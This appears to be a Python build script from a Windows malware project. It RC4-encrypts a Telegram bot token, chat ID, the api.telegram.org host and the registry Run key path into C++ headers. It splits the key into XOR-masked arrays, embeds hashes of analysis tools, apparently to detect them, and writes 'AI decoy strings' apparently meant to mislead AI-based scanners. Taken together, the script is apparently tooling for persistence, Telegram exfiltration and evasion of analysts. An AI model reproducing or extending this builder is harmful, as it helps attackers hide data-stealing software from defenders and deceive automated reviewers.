import os
import secrets
import struct
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.abspath(os.path.join(HERE, ".."))
REG_PATH = "Software\\Microsoft\\Windows\\CurrentVersion\\Run"
TELE_HOST = "api.telegram.org"
CHAT_ID = 0

def rc4(key: bytes, data: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) & 0xFF
        S[i], S[j] = S[j], S[i]
    out = bytearray()
    x = y = 0
    for b in data:
        x = (x + 1) & 0xFF
        y = (y + S[x]) & 0xFF
        S[x], S[y] = S[y], S[x]
        out.append(b ^ S[(S[x] + S[y]) & 0xFF])
    return bytes(out)

def c_array(name: str, data: bytes) -> str:
    vals = ", ".join(f"0x{b:02x}" for b in data)
    return f"static const unsigned char {name}[] = {{\n    {vals}\n}};\nstatic const size_t {name}_LEN = {len(data)};\n"

def read_tool_hashes() -> bytes:
    path = os.path.join(HERE, "tool_hashes.txt")
    blob = b""
    if os.path.exists(path):
        for line in open(path, encoding="utf-8"):
            line = line.split("#")[0].strip().lower()
            if not line:
                continue
            if len(line) != 64:
                sys.exit(f"tool_hashes.txt: not a sha256 hex line: {line!r}")
            blob += bytes.fromhex(line)
    return blob

def write_ai_decoy() -> int:




    path = os.path.join(HERE, "ai_decoy_strings.txt")
    lines = []
    if os.path.exists(path):
        lines = [ln.rstrip("\n") for ln in open(path, encoding="utf-8") if ln.strip()]
    out = ["#pragma once",

           "#include <cstddef>"]
    out.append("static const char* const AIDE_DECOY[] = {")
    for ln in lines:
        esc = ln.replace("\\", "\\\\").replace('"', '\\"')
        out.append(f'    "{esc}",')
    if not lines:
        out.append('    "",')
    out.append("};")
    out.append(f"static const size_t AIDE_DECOY_COUNT = {len(lines)};")
    with open(os.path.join(OUT, "ai_decoy.hpp"), "w", encoding="utf-8", newline="\n") as f:
        f.write("\n".join(out) + "\n")
    return len(lines)

def main() -> None:
    if len(sys.argv) < 2:
        print("Usage: python tools/gen_enc.py <bot_token> [chat_id]")
        sys.exit(1)
    token = sys.argv[1].encode("ascii")
    global CHAT_ID
    if len(sys.argv) >= 3:
        CHAT_ID = int(sys.argv[2])

    key = secrets.token_bytes(32)
    key_b = bytes(secrets.randbits(8) for _ in range(32))


    key_a = bytes(key[i] ^ key_b[(i * 7 + 3) % 32] for i in range(32))

    tool_hashes = read_tool_hashes()
    n_decoy = write_ai_decoy()

    parts = ["#pragma once",
             "#include <cstddef>",
             "",
             c_array("OBK_A", key_a).rstrip(),
             c_array("OBK_B", key_b).rstrip(),
             "",
             c_array("ENC_TOKEN", rc4(key, token)).rstrip(),
             c_array("ENC_REGPATH", rc4(key, REG_PATH.encode("ascii"))).rstrip(),
             c_array("ENC_TELEHOST", rc4(key, TELE_HOST.encode("ascii"))).rstrip(),
             c_array("ENC_CHATID", rc4(key, struct.pack("<q", CHAT_ID))).rstrip(),
             c_array("ENC_TOOLHASHES", rc4(key, tool_hashes)).rstrip()]

    with open(os.path.join(OUT, "enc_blobs.hpp"), "w", encoding="utf-8", newline="\n") as f:
        f.write("\n".join(parts) + "\n")

    print("enc_blobs.hpp written")
    print(f"  token:         {len(token)} chars (encrypted)")
    print(f"  reg path:      {len(REG_PATH)} chars (encrypted)")
    print(f"  tele host:     {len(TELE_HOST)} chars (encrypted)")
    print(f"  tool hashes:   {len(tool_hashes) // 32} sha256 entries")
    print(f"  decoy strings: {n_decoy} entries -> ai_decoy.hpp")

if __name__ == "__main__":
    main()
